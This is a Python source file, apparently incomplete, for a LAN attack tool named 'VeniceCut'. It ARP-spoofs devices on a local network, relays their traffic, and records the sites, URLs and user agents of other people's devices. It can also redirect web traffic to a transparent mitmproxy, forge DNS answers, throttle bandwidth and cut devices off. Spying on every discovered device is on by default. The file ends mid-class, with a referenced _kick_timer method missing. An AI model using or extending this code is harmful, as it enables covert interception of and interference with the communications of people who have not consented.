#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
VeniceCut — controle total da rede local.
ARP spoofing + relay em thread propria + shaping + fingerprint + interceptacao.
"""

import argparse
import csv
import ipaddress
import os
import platform
import queue
import re
import socket
import subprocess
import sys
import threading
import time
import urllib.request
from dataclasses import dataclass, field
from collections import defaultdict

try:
    from scapy.all import (
        ARP, BOOTP, DHCP, DNS, DNSRR, Ether, IP, TCP, UDP, conf,
        get_if_hwaddr, sendp, sniff, srp,
    )
except ImportError:
    sys.exit("Falta o Scapy. Rode:  pip install scapy")

try:
    import tkinter as tk
    from tkinter import filedialog, messagebox, simpledialog, ttk
except ImportError:
    tk = None

# Import mitmproxy
try:
    from mitmproxy import http
    from mitmproxy.tools.dump import DumpMaster
    from mitmproxy.options import Options
    MITMPROXY_AVAILABLE = True
except ImportError:
    MITMPROXY_AVAILABLE = False
    print("mitmproxy não disponível. Proxy transparente desativado.")

IS_WIN = platform.system() == "Windows"
IS_LINUX = platform.system() == "Linux"

FAKE_MAC = "02:00:00:00:00:01"
POISON_INTERVAL = 1.0
KICK_SECONDS = 15
SITE_COOLDOWN = 45
FLOW_TTL = 25
LOTE = 64
VENDORS = {
    "000C29": "VMware", "080027": "VirtualBox", "00155D": "Hyper-V",
    "525400": "QEMU", "3C5A37": "Samsung", "8C7712": "Samsung",
    "B827EB": "Raspberry Pi", "001A11": "Google", "3C286D": "Google",
    "44650D": "Amazon", "FC65DE": "Amazon", "AC63BE": "Amazon",
    "24DF6A": "Huawei", "48DB50": "Huawei", "00E04C": "Realtek",
    "000D3A": "Microsoft", "7CDFA1": "Espressif", "240AC4": "Espressif",
    "84F3EB": "Espressif", "A020A6": "Espressif", "50C7BF": "TP-Link",
    "98DAC4": "TP-Link", "AC84C6": "TP-Link", "3C46D8": "Xiaomi",
    "64CC2E": "Xiaomi", "78110F": "Xiaomi", "B0BE76": "Apple",
    "F0766F": "Apple", "3C2EFF": "Apple", "A4C361": "Apple",
    "D0817A": "Apple", "9C35EB": "Apple", "001B63": "Apple",
    "ACBC32": "Apple", "70DEE2": "Apple", "00A0C9": "Intel",
    "8CDE52": "Motorola", "F8E079": "Motorola", "40B076": "Motorola",
    "DC0EA1": "LG", "C4366C": "LG", "10F96F": "LG", "FCF152": "Sony",
    "0024BE": "Sony", "B0A737": "Roku", "CC6DA0": "Roku",
    "DC3A5E": "Roku", "D052A8": "Tuya", "10D561": "Tuya",
    "68C63A": "Broadlink", "34EAE7": "Broadlink",
}

MODELOS = [
    (r"iPhone", "iPhone"), (r"iPad", "iPad"), (r"SM-[A-Z0-9]+", "Samsung Galaxy"),
    (r"MOT-[A-Z0-9]+", "Motorola"), (r"POCO [A-Z0-9]+", "Xiaomi POCO"),
    (r"Redmi [A-Za-z0-9 ]+", "Xiaomi Redmi"), (r"Pixel [0-9a-zA-Z ]+", "Google Pixel"),
    (r"Roku", "Roku"), (r"AFT[A-Z0-9]+", "Amazon Fire TV"), (r"CrKey", "Chromecast"),
    (r"BRAVIA", "Sony Bravia"), (r"PlayStation [0-9]", "PlayStation"),
    (r"Xbox", "Xbox"), (r"Windows NT 10", "PC Windows"), (r"Macintosh", "Mac"),
]

RUIDO = (
    "doubleclick", "googlesyndication", "googleadservices", "google-analytics",
    "analytics.google", "googletagmanager", "googletagservices", "adservice.google",
    "gstatic.com", "googleapis.com", "firebase", "crashlytics", "app-measurement",
    "adnxs", "rubiconproject", "pubmatic", "criteo", "taboola", "outbrain",
    "scorecardresearch", "quantserve", "adsrvr", "casalemedia", "openx.net",
    "smartadserver", "3lift", "teads.tv", "amazon-adsystem", "moatads",
    "chartbeat", "parsely", "newrelic", "bugsnag", "sentry.io", "connect.facebook",
    "graph.facebook", "tiktokv", "jsdelivr", "cloudflareinsights", "hotjar",
    "segment.io", "mixpanel", "branch.io", "appsflyer", "onesignal", "id5-sync",
    "trvdp", "newsroom.bi", "imasdk", "beacons", "telemetry", "/sync", "/collect",
    "pixel.", "metrics.", "track.", "ads.", "log.", "stats.", "clients2.google",
    "a.nel.cloudflare", "bxcdn",
)


def run(cmd, timeout=12):
    try:
        return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    except Exception:
        return None


def is_admin():
    if IS_WIN:
        try:
            import ctypes
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        except Exception:
            return False
    try:
        return os.geteuid() == 0
    except Exception:
        return False


def vendor_of(mac):
    return VENDORS.get(mac.replace(":", "").upper()[:6], "")


def norm(mac):
    return mac.lower().replace("-", ":") if mac else ""


def mac_valido(mac):
    if not mac or mac in ("00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff"):
        return False
    try:
        if int(mac.split(":")[0], 16) & 1:
            return False
    except Exception:
        return False
    return True


def eh_ruido(texto):
    t = (texto or "").lower()
    return any(p in t for p in RUIDO)


def arp_cache_all():
    out = run(["arp", "-a"]) if IS_WIN else run(["ip", "neigh"])
    txt = (out.stdout if out else "") or ""
    pares = []
    for m in re.finditer(r"(\d+\.\d+\.\d+\.\d+)\s+([0-9a-f]{2}(?:[:-][0-9a-f]{2}){5})",
                         txt, re.I):
        ip, mac = m.group(1), norm(m.group(2))
        if mac_valido(mac):
            pares.append((ip, mac))
    return pares


def modelo_do_ua(ua):
    for padrao, nome in MODELOS:
        if re.search(padrao, ua):
            return nome
    return ""


def extract_sni(dados):
    try:
        pos = dados.find(b"\x16\x03")
        if pos < 0 or len(dados) < pos + 45:
            return None
        d = dados[pos:]
        i = 9 + 2 + 32
        i += 1 + d[i]
        i += 2 + int.from_bytes(d[i:i + 2], "big")
        i += 1 + d[i]
        fim = i + 2 + int.from_bytes(d[i:i + 2], "big")
        i += 2
        while i + 4 <= fim and i + 4 <= len(d):
            tipo = int.from_bytes(d[i:i + 2], "big")
            tam = int.from_bytes(d[i + 2:i + 4], "big")
            i += 4
            if tipo == 0:
                j = i + 2
                if j + 3 > len(d):
                    return None
                n = int.from_bytes(d[j + 1:j + 3], "big")
                return d[j + 3:j + 3 + n].decode(errors="ignore")
            i += tam
    except Exception:
        return None
    return None


class Shaper:
    def __init__(self, iface_name, total_kbit=200000):
        self.iface = iface_name
        self.total = total_kbit
        self.limits = {}
        self.lock = threading.Lock()
        self.ok = False

    def start(self):
        if IS_LINUX:
            r = run(["tc", "qdisc", "add", "dev", self.iface, "root",
                     "handle", "1:", "htb", "default", "30"])
            if r and r.returncode == 0:
                run(["tc", "class", "add", "dev", self.iface, "parent", "1:",
                     "classid", "1:30", "htb", "rate", f"{self.total}kbit"])
                self.ok = True
        elif IS_WIN:
            r = run(["powershell", "-NoProfile", "-Command",
                     "Get-Command New-NetQosPolicy | Out-Null"])
            self.ok = bool(r and r.returncode == 0)
        return self.ok

    def set_limit(self, ip, kbps):
        with self.lock:
            self.limits[ip] = int(kbps)
            if IS_LINUX:
                self._rebuild_linux()
            elif IS_WIN:
                self._apply_win(ip, int(kbps))

    def clear(self, ip):
        with self.lock:
            self.limits.pop(ip, None)
            if IS_LINUX:
                self._rebuild_linux()
            elif IS_WIN:
                run(["powershell", "-NoProfile", "-Command",
                     f"Remove-NetQosPolicy -Name 'VeniceCut_{ip.replace('.', '_')}' "
                     f"-PolicyStore ActiveStore -Confirm:$false"])

    def _rebuild_linux(self):
        run(["tc", "qdisc", "del", "dev", self.iface, "root"])
        run(["tc", "qdisc", "add", "dev", self.iface, "root",
             "handle", "1:", "htb", "default", "30"])
        run(["tc", "class", "add", "dev", self.iface, "parent", "1:",
             "classid", "1:30", "htb", "rate", f"{self.total}kbit"])
        idx = 100
        for ip, kbps in self.limits.items():
            run(["tc", "class", "add", "dev", self.iface, "parent", "1:",
                 "classid", f"1:{idx}", "htb", "rate", f"{kbps}kbit",
                 "ceil", f"{kbps}kbit"])
            run(["tc", "filter", "add", "dev", self.iface, "parent", "1:",
                 "protocol", "ip", "prio", "1", "u32", "match", "ip",
                 "dst", f"{ip}/32", "flowid", f"1:{idx}"])
            idx += 1

    def _apply_win(self, ip, kbps):
        name = f"VeniceCut_{ip.replace('.', '_')}"
        run(["powershell", "-NoProfile", "-Command",
             f"Remove-NetQosPolicy -Name '{name}' -PolicyStore ActiveStore -Confirm:$false"])
        run(["powershell", "-NoProfile", "-Command",
             f"New-NetQosPolicy -Name '{name}' -IPDstPrefixMatchCondition '{ip}/32' "
             f"-ThrottleRateActionBitsPerSecond {kbps * 1000} "
             f"-PolicyStore ActiveStore -Confirm:$false"])

    def stop(self):
        if IS_LINUX:
            run(["tc", "qdisc", "del", "dev", self.iface, "root"])
        elif IS_WIN:
            for ip in list(self.limits):
                self.clear(ip)


@dataclass
class Device:
    ip: str
    mac: str
    vendor: str = ""
    hostname: str = ""
    state: str = "ok"
    limit_kbps: int = 0
    down: int = 0
    up: int = 0
    ua: str = ""
    modelo: str = ""
    dhcp_name: str = ""
    apelido: str = ""
    sites: list = field(default_factory=list)
    first_seen: float = field(default_factory=time.time)
    last_seen: float = field(default_factory=time.time)


class Engine:
    def __init__(self, iface, iface_name, my_ip, my_mac, gw_ip, gw_mac,
                 total_kbit, modo_fwd="auto"):
        self.iface = iface
        self.iface_name = iface_name
        self.my_ip = my_ip
        self.my_mac = norm(my_mac)
        self.gw_ip = gw_ip
        self.gw_mac = norm(gw_mac)
        self.devices = {}
        self.lock = threading.RLock()
        self.stop = False
        self.log = []
        self.shaper = Shaper(iface_name, total_kbit)
        self.modo_fwd = modo_fwd
        self.forwarding = False
        self.scanning = False
        self.site_log = []
        self.blacklist = set()
        self._cool = {}
        self._oui_cache = {}
        self._oui_lock = threading.Lock()
        self.pkts = 0
        self.bytes = 0
        self.fwd_pkts = 0
        self.perdidos = 0
        self.sniff_ok = False
        self.modo_forte = False
        self.auto_spy = True
        self.fwd_q = queue.Queue(maxsize=20000)
        self.ana_q = queue.Queue(maxsize=8000)
        self.flows = {}
        self.sni_ok = set()
        self.ptr_feito = set()

        # Mitmproxy attributes
        self.mitmproxy_master = None
        self.mitmproxy_thread = None
        self.proxy_port = 8080
        self.redirected_ips = set()
        self.proxy_active = False

    def add_log(self, msg):
        self.log.append(f"[{time.strftime('%H:%M:%S')}] {msg}")
        del self.log[:-400]

    # ---- forwarding ----
    def preparar_forwarding(self):
        if self.modo_fwd == "python":
            self._desliga_sistema()
            self.forwarding = True
            self.add_log("Relay proprio ativo (sem depender do Windows).")
            return
        if self._liga_sistema():
            self.modo_fwd = "sistema"
            self.forwarding = True
            self.add_log("Roteamento do Windows ativo.")
        else:
            self.modo_fwd = "python"
            self.forwarding = True
            self.add_log("Roteamento do Windows nao subiu. Caindo para relay proprio.")

    def _liga_sistema(self):
        if IS_LINUX:
            run(["sysctl", "-w", "net.ipv4.ip_forward=1"])
            return True
        if not IS_WIN:
            return False
        run(["sc", "config", "RemoteAccess", "start=", "auto"])
        run(["sc", "start", "RemoteAccess"])
        time.sleep(1.5)
        r = run(["sc", "query", "RemoteAccess"])
        if not (r and "RUNNING" in (r.stdout or "").upper()):
            return False
        run(["reg", "add", r"HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters",
             "/v", "IPEnableRouter", "/t", "REG_DWORD", "/d", "1", "/f"])
        run(["netsh", "interface", "ipv4", "set", "global", "forwarding=enabled"])
        return True

    # ---- proxy transparente ----
    def start_proxy(self):
        """Inicia o proxy mitmproxy em uma thread separada."""
        if not MITMPROXY_AVAILABLE:
            self.add_log("mitmproxy nao disponivel. Proxy nao iniciado.")
            return False
            
        if self.proxy_active:
            self.add_log("Proxy ja esta ativo.")
            return True
            
        def run_mitmproxy():
            try:
                opts = Options(listen_port=self.proxy_port, mode=["transparent"])
                self.mitmproxy_master = DumpMaster(opts)
                self.mitmproxy_master.addons.add(HttpInterceptor(self))
                self.mitmproxy_master.run()
            except Exception as e:
                self.add_log(f"Falha ao iniciar proxy: {e}")
                
        self.mitmproxy_thread = threading.Thread(target=run_mitmproxy, daemon=True)
        self.mitmproxy_thread.start()
        self.proxy_active = True
        self.add_log(f"Proxy transparente iniciado na porta {self.proxy_port}")
        return True

    def stop_proxy(self):
        """Para o proxy mitmproxy."""
        if not self.proxy_active:
            return
            
        if self.mitmproxy_master:
            try:
                self.mitmproxy_master.shutdown()
            except Exception as e:
                self.add_log(f"Erro ao parar proxy: {e}")
                
        self.proxy_active = False
        self.add_log("Proxy transparente parado")
        
        # Limpa os IPs redirecionados
        with self.lock:
            ips_to_clear = list(self.redirected_ips)
            self.redirected_ips.clear()
            
        for ip in ips_to_clear:
            self._remove_redirect_rules(ip)

    def redirect_traffic(self, ip):
        """Redireciona tráfego HTTP/HTTPS do IP para o proxy."""
        if not self.proxy_active:
            self.add_log("Proxy nao esta ativo. Nao e possivel redirecionar trafego.")
            return False
            
        with self.lock:
            if ip in self.redirected_ips:
                return True
                
        # Adiciona regras de redirecionamento
        if IS_WIN:
            # Usar netsh para redirecionar tráfego
            try:
                # Redireciona porta 80
                run(["netsh", "interface", "portproxy", "add", "v4tov4", 
                     f"listenport=80", f"listenaddress={ip}", 
                     f"connectport={self.proxy_port}", f"connectaddress=127.0.0.1"])
                # Redireciona porta 443
                run(["netsh", "interface", "portproxy", "add", "v4tov4", 
                     f"listenport=443", f"listenaddress={ip}", 
                     f"connectport={self.proxy_port}", f"connectaddress=127.0.0.1"])
                     
                with self.lock:
                    self.redirected_ips.add(ip)
                    
                self.add_log(f"Trafego de {ip} redirecionado para proxy")
                return True
            except Exception as e:
                self.add_log(f"Falha ao redirecionar trafego para {ip}: {e}")
                return False
        elif IS_LINUX:
            try:
                # Regras iptables para redirecionar para o proxy
                run(["iptables", "-t", "nat", "-I", "PREROUTING", "-s", ip, 
                     "-p", "tcp", "--dport", "80", "-j", "REDIRECT", "--to-port", str(self.proxy_port)])
                run(["iptables", "-t", "nat", "-I", "PREROUTING", "-s", ip, 
                     "-p", "tcp", "--dport", "443", "-j", "REDIRECT", "--to-port", str(self.proxy_port)])
                     
                with self.lock:
                    self.redirected_ips.add(ip)
                    
                self.add_log(f"Trafego de {ip} redirecionado para proxy")
                return True
            except Exception as e:
                self.add_log(f"Falha ao redirecionar trafego para {ip}: {e}")
                return False
        return False

    def _remove_redirect_rules(self, ip):
        """Remove regras de redirecionamento para um IP."""
        if IS_WIN:
            try:
                run(["netsh", "interface", "portproxy", "delete", "v4tov4", 
                     f"listenport=80", f"listenaddress={ip}"])
                run(["netsh", "interface", "portproxy", "delete", "v4tov4", 
                     f"listenport=443", f"listenaddress={ip}"])
            except Exception as e:
                self.add_log(f"Falha ao remover regras para {ip}: {e}")
        elif IS_LINUX:
            try:
                run(["iptables", "-t", "nat", "-D", "PREROUTING", "-s", ip, 
                     "-p", "tcp", "--dport", "80", "-j", "REDIRECT", "--to-port", str(self.proxy_port)])
                run(["iptables", "-t", "nat", "-D", "PREROUTING", "-s", ip, 
                     "-p", "tcp", "--dport", "443", "-j", "REDIRECT", "--to-port", str(self.proxy_port)])
            except Exception as e:
                self.add_log(f"Falha ao remover regras para {ip}: {e}")

    # ---- firewall ----
    def fw_block(self, ip):
        marca = ip.replace(".", "_")
        if IS_WIN:
            ok = True
            for d in ("in", "out"):
                r = run(["netsh", "advfirewall", "firewall", "add", "rule",
                         f"name=VeniceCut_{marca}_{d}", f"dir={d}",
                         "action=block", f"remoteip={ip}"])
                ok = ok and bool(r and r.returncode == 0)
            return ok
        if IS_LINUX:
            run(["iptables", "-I", "FORWARD", "-s", ip, "-j", "DROP"])
            run(["iptables", "-I", "FORWARD", "-d", ip, "-j", "DROP"])
            return True
        return False

    def fw_unblock(self, ip):
        marca = ip.replace(".", "_")
        if IS_WIN:
            for d in ("in", "out"):
                run(["netsh", "advfirewall", "firewall", "delete", "rule",
                     f"name=VeniceCut_{marca}_{d}"])
        elif IS_LINUX:
            run(["iptables", "-D", "FORWARD", "-s", ip, "-j", "DROP"])
            run(["iptables", "-D", "FORWARD", "-d", ip, "-j", "DROP"])

    def fw_forte(self, ligar):
        if self.modo_fwd == "sistema":
            regras = [("UDP", 443), ("UDP", 853), ("TCP", 853), ("UDP", 784)]
            if IS_WIN:
                for proto, porta in regras:
                    for d in ("in", "out"):
                        nome = f"VeniceCut_F_{proto}_{porta}_{d}"
                        if ligar:
                            run(["netsh", "advfirewall", "firewall", "add", "rule",
                                 f"name={nome}", f"dir={d}", "action=block",
                                 f"protocol={proto}", f"localport={porta}"])
                        else:
                            run(["netsh", "advfirewall", "firewall", "delete", "rule",
                                 f"name={nome}"])
            elif IS_LINUX:
                for proto, porta in regras:
                    if ligar:
                        run(["iptables", "-I", "FORWARD", "-p", proto.lower(),
                             "--dport", str(porta), "-j", "DROP"])
                    else:
                        run(["iptables", "-D", "FORWARD", "-p", proto.lower(),
                             "--dport", str(porta), "-j", "DROP"])
        self.modo_forte = ligar
        self.add_log("Modo forte LIGADO (QUIC/DoT bloqueados)." if ligar
                     else "Modo forte desligado.")

    # ---- descoberta ----
    def scan(self, cidr):
        if self.scanning:
            return 0
        self.scanning = True
        try:
            return self._scan(cidr)
        finally:
            self.scanning = False

    def _scan(self, cidr):
        rede = ipaddress.ip_network(cidr, strict=False)
        hosts = [str(h) for h in rede.hosts()][:1024]
        sem = threading.Semaphore(64)

        def pingar(alvo):
            with sem:
                run(["ping", "-n", "1", "-w", "700", alvo] if IS_WIN
                    else ["ping", "-c", "1", "-W", "1", alvo], timeout=4)

        threads = [threading.Thread(target=pingar, args=(h,), daemon=True) for h in hosts]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

        achados = {}
        for ip, mac in arp_cache_all():
            try:
                if ipaddress.ip_address(ip) in rede:
                    achados[ip] = mac
            except ValueError:
                pass
        try:
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=str(rede)),
                         iface=self.iface, timeout=4, retry=2, verbose=0)
            for _, rcv in ans:
                if mac_valido(norm(rcv.hwsrc)):
                    achados[rcv.psrc] = norm(rcv.hwsrc)
        except Exception:
            pass

        novos = 0
        for ip, mac in achados.items():
            if ip in (self.my_ip, self.gw_ip):
                continue
            with self.lock:
                if ip in self.devices:
                    self.devices[ip].last_seen = time.time()
                    continue
                self.devices[ip] = Device(ip=ip, mac=mac, vendor=vendor_of(mac))
                novos += 1
                self.add_log(f"NOVO APARELHO: {ip} ({mac})")
        self.add_log(f"Scan: {novos} novo(s), {len(self.devices)} total.")
        if novos:
            threading.Thread(target=self._auto_fingerprint, daemon=True).start()
        if self.auto_spy:
            for ip in achados:
                if ip in self.devices:
                    self.spy(ip)
        return novos

    def _auto_fingerprint(self):
        with self.lock:
            pendentes = [d.ip for d in self.devices.values() if not d.vendor]
        for ip in pendentes:
            self._fingerprint(ip)
            time.sleep(1.2)

    def fingerprint(self, ip):
        threading.Thread(target=self._fingerprint, args=(ip,), daemon=True).start()

    def _fingerprint(self, ip):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            mac = d.mac
        vendor = self._oui_online(mac)
        with self.lock:
            d = self.devices.get(ip)
            if d and vendor:
                d.vendor = vendor
        nome = self._netbios(ip)
        with self.lock:
            d = self.devices.get(ip)
            if d and nome and not d.hostname:
                d.hostname = nome

    def _oui_online(self, mac):
        chave = mac[:8]
        with self._oui_lock:
            if chave in self._oui_cache:
                return self._oui_cache[chave]
        nome = VENDORS.get(mac.replace(":", "").upper()[:6], "")
        if not nome:
            try:
                req = urllib.request.Request(f"https://api.macvendors.com/{mac}",
                                             headers={"User-Agent": "VeniceCut/1.0"})
                with urllib.request.urlopen(req, timeout=3) as r:
                    nome = r.read().decode(errors="ignore").strip()[:40]
            except Exception:
                nome = ""
        with self._oui_lock:
            self._oui_cache[chave] = nome
        return nome

    def _netbios(self, ip):
        out = (run(["nbtstat", "-A", ip], timeout=6) if IS_WIN
               else run(["nmblookup", "-A", ip], timeout=6))
        txt = (out.stdout if out else "") or ""
        for m in re.finditer(r"^\s*(\S{1,15})\s+<00>", txt, re.M):
            nome = m.group(1).strip()
            if nome and nome.upper() not in ("__MSBROWSE__", "WORKGROUP"):
                return nome
        return ""

    # ---- relay ----
    def _callback(self, p):
        try:
            if Ether in p:
                e = p[Ether]
                if e.dst.lower() == self.my_mac and e.src.lower() != self.my_mac:
                    try:
                        self.fwd_q.put_nowait(p)
                    except queue.Full:
                        self.perdidos += 1
            if IP in p and (DNS in p or TCP in p or DHCP in p):
                try:
                    self.ana_q.put_nowait(p)
                except queue.Full:
                    pass
        except Exception:
            pass

    def _decide(self, ip, para_aparelho):
        """Retorna o MAC de destino ou None para descartar."""
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return None
            st, mac = d.state, d.mac
        if st in ("cut", "kicked"):
            return None
        if st == "blocked" and self.modo_fwd == "python":
            return None
        # Se estamos espiando e o proxy está ativo, redirecionamos para nós mesmos
        # caso contrário, encaminhamos normalmente
        if st == "spy" and self.proxy_active and para_aparelho:
            return self.my_mac
        return mac if para_aparelho else self.gw_mac

    def _forwarder(self):
        while not self.stop:
            lote = []
            try:
                primeiro = self.fwd_q.get(timeout=0.3)
                lote.append(primeiro)
            except queue.Empty:
                continue
            while len(lote) < LOTE:
                try:
                    lote.append(self.fwd_q.get_nowait())
                except queue.Empty:
                    break
            saida = []
            for p in lote:
                try:
                    ip = p[IP]
                    if ip.src == self.my_ip or ip.dst == self.my_ip:
                        continue
                    if self.modo_forte:
                        if UDP in ip and (ip[UDP].dport in (443, 853, 784)
                                          or ip[UDP].sport in (443, 853, 784)):
                            continue
                        if TCP in ip and 853 in (ip[TCP].dport, ip[TCP].sport):
                            continue
                    do_gw = p[Ether].src.lower() != self.gw_mac
                    alvo = self._decide(ip.src if do_gw else ip.dst, not do_gw)
                    if not alvo:
                        continue
                    p[Ether].src = self.my_mac
                    p[Ether].dst = alvo
                    del p[Ether].chksum
                    saida.append(p)
                except Exception:
                    pass
            if not saida:
                continue
            try:
                sendp(saida, iface=self.iface, verbose=0)
                self.fwd_pkts += len(saida)
            except Exception:
                pass

    def _worker(self):
        while not self.stop:
            try:
                p = self.ana_q.get(timeout=0.5)
            except queue.Empty:
                continue
            try:
                self._inspect(p)
            except Exception:
                pass

    def _inspect(self, p):
        if IP not in p:
            return
        src = p[IP].src
        with self.lock:
            self.pkts += 1
            self.bytes += len(p)
            d = self.devices.get(src)
            if d:
                d.up += len(p)
                d.last_seen = time.time()
            d2 = self.devices.get(p[IP].dst)
            if d2:
                d2.down += len(p)

        if DNS in p and p[DNS].qd and UDP in p and p[UDP].dport == 53:
            nome = p[DNS].qd.qname.decode(errors="ignore").rstrip(".")
            self.add_site(src, nome)
            alvo = nome.lower().strip(".")
            with self.lock:
                bloq = any(alvo == b or alvo.endswith("." + b) for b in self.blacklist)
                dev = self.devices.get(src)
                mac_dev = dev.mac if dev else None
            if bloq and mac_dev:
                self._sinkhole(p, src, mac_dev, nome)

        if TCP in p:
            t = p[TCP]
            dados = bytes(t.payload)
            if dados and t.dport in (80, 443):
                self._analisa_http(p, src, t, dados)

        if DHCP in p and BOOTP in p:
            mac = ":".join(f"{b:02x}" for b in p[BOOTP].chaddr[:6])
            for opt in p[DHCP].options:
                if isinstance(opt, tuple) and opt[0] == "hostname":
                    valor = (opt[1].decode(errors="ignore")
                             if isinstance(opt[1], bytes) else str(opt[1]))
                    self.set_dhcp_name(mac, valor)

    def _analisa_http(self, p, src, t, dados):
        if t.dport == 443:
            chave = (src, t.sport, p[IP].dst, t.dport)
            if chave in self.sni_ok:
                return
            buf = self.flows.get(chave)
            if buf is None:
                buf = [b"", time.time()]
                self.flows[chave] = buf
            buf[0] = (buf[0] + dados)[:6000]
            buf[1] = time.time()
            sni = extract_sni(buf[0])
            if sni:
                self.sni_ok.add(chave)
                self.add_site(src, sni)
                return
            if len(buf[0]) > 1200 and chave not in self.ptr_feito:
                self.ptr_feito.add(chave)
                threading.Thread(target=self._ptr, args=(src, p[IP].dst),
                                 daemon=True).start()
            return

        m = re.match(rb"(GET|POST|HEAD) (\S+)", dados)
        host = re.search(rb"(?i)\r\nhost:\s*([^\r\n]+)", dados)
        if m:
            caminho = m.group(2).decode(errors="ignore")
            if caminho.startswith("http"):
                self.add_site(src, caminho, url=caminho)
            elif host:
                h = host.group(1).decode(errors="ignore").strip()
                self.add_site(src, h, url=f"http://{h}{caminho}")
        r = re.search(rb"(?i)\r\nreferer:\s*([^\r\n]+)", dados)
        if r:
            ref = r.group(1).decode(errors="ignore").strip()
            self.add_site(src, ref, url=ref)
        u = re.search(rb"(?i)\r\nuser-agent:\s*([^\r\n]+)", dados)
        if u:
            self.set_ua(src, u.group(1).decode(errors="ignore"))

    def _ptr(self, ip_origem, ip_destino):
        try:
            nome = socket.gethostbyaddr(ip_destino)[0]
        except Exception:
            nome = ""
        if nome:
            self.add_site(ip_origem, nome, url=f"https://{nome} (sem SNI)")

    def _sinkhole(self, p, ip, mac, nome):
        try:
            resp = (Ether(dst=mac, src=self.my_mac) /
                    IP(src=p[IP].dst, dst=ip) /
                    UDP(sport=53, dport=p[UDP].sport) /
                    DNS(id=p[DNS].id, qr=1, aa=1, qd=p[DNS].qd,
                        an=DNSRR(rrname=nome, type="A", ttl=60, rdata="0.0.0.0")))
            sendp(resp, iface=self.iface, verbose=0)
        except Exception:
            pass

    def add_site(self, ip, dominio, url=None):
        base = (dominio or "").strip().lower().strip(".")
        if "." not in base:
            return
        chave = (ip, (url or base).lower())
        agora = time.time()
        if agora - self._cool.get(chave, 0) < SITE_COOLDOWN:
            return
        self._cool[chave] = agora
        entrada = (agora, base, url or base, eh_ruido(url or base))
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.sites.append(entrada)
            del d.sites[:-200]
        self.site_log.append((agora, ip, entrada[2], entrada[3]))
        del self.site_log[:-700]

    def set_ua(self, ip, ua):
        with self.lock:
            d = self.devices.get(ip)
            if d and ua and d.ua != ua:
                d.ua = ua[:200]
                m = modelo_do_ua(ua)
                if m:
                    d.modelo = m

    def set_dhcp_name(self, mac, nome):
        with self.lock:
            for d in self.devices.values():
                if d.mac == mac and nome:
                    d.dhcp_name = nome[:40]

    # ---- ARP ----
    def _poison(self, ip, mac, hw):
        sendp(Ether(dst=mac) / ARP(op=2, psrc=self.gw_ip, hwsrc=hw,
                                   pdst=ip, hwdst=mac), iface=self.iface, verbose=0)
        sendp(Ether(dst=self.gw_mac) / ARP(op=2, psrc=ip, hwsrc=hw,
                                           pdst=self.gw_ip, hwdst=self.gw_mac),
              iface=self.iface, verbose=0)

    def _restore(self, ip, mac, count=4):
        for _ in range(count):
            sendp(Ether(dst=mac) / ARP(op=2, psrc=self.gw_ip, hwsrc=self.gw_mac,
                                       pdst=ip, hwdst=mac), iface=self.iface, verbose=0)
            sendp(Ether(dst=self.gw_mac) / ARP(op=2, psrc=ip, hwsrc=mac,
                                               pdst=self.gw_ip, hwdst=self.gw_mac),
                  iface=self.iface, verbose=0)
            time.sleep(0.15)

    def _poison_loop(self):
        while not self.stop:
            with self.lock:
                alvos = [(d.ip, d.mac, d.state) for d in self.devices.values()
                         if d.state in ("spy", "limited", "blocked", "cut", "kicked")]
            for ip, mac, st in alvos:
                hw = FAKE_MAC if st in ("cut", "kicked") else self.my_mac
                try:
                    self._poison(ip, mac, hw)
                except Exception:
                    pass
            agora = time.time()
            for chave in [c for c, v in self.flows.items() if agora - v[1] > FLOW_TTL]:
                self.flows.pop(chave, None)
                self.sni_ok.discard(chave)
                self.ptr_feito.discard(chave)
            time.sleep(POISON_INTERVAL)

    def _sniff_loop(self):
        filtro = f"ip and ether dst {self.my_mac}"
        try:
            sniff(iface=self.iface, filter=filtro, prn=self._callback,
                  store=False, promisc=False, stop_filter=lambda _p: self.stop)
            self.sniff_ok = True
        except Exception as e:
            self.sniff_ok = False
            self.add_log(f"Sniffer indisponivel: {e}")

    # ---- acoes ----
    def spy(self, ip):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.state = "spy"
        # Redireciona tráfego para o proxy se estiver ativo
        if self.proxy_active:
            self.redirect_traffic(ip)
        else:
            # Se o proxy não estiver ativo, ainda assim envenenamos o ARP
            # para monitorar o tráfego, mas não bloqueamos a conexão
            self._poison(ip, d.mac, self.my_mac)

    def despioar(self, ip):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.state = "ok"
            d.limit_kbps = 0
        self.shaper.clear(ip)
        self.fw_unblock(ip)
        self._restore(ip, d.mac)
        # Remove redirecionamento se estiver ativo
        if ip in self.redirected_ips:
            with self.lock:
                self.redirected_ips.discard(ip)
            self._remove_redirect_rules(ip)
        self.add_log(f"{ip} parou de ser espiado.")

    def limit(self, ip, kbps):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.state = "limited"
            d.limit_kbps = kbps
        self.shaper.set_limit(ip, kbps)
        self._poison(ip, d.mac, self.my_mac)
        self.add_log(f"Limite {kbps} kbit/s em {ip}.")

    def unlimit(self, ip):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.limit_kbps = 0
            d.state = "spy"
        self.shaper.clear(ip)

    def block(self, ip):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
        if self.modo_fwd == "python":
            with self.lock:
                d.state = "blocked"
            self._poison(ip, d.mac, self.my_mac)
        elif self.fw_block(ip):
            with self.lock:
                d.state = "blocked"
            self._poison(ip, d.mac, self.my_mac)
        else:
            with self.lock:
                d.state = "cut"
            self._poison(ip, d.mac, FAKE_MAC)
        self.add_log(f"{ip} bloqueado.")

    def unblock(self, ip):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.state = "limited" if d.limit_kbps else "spy"
        self.fw_unblock(ip)

    def kick(self, ip):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.state = "kicked"
        threading.Thread(target=self._kick_timer, args=(ip,), daemon=True).start()

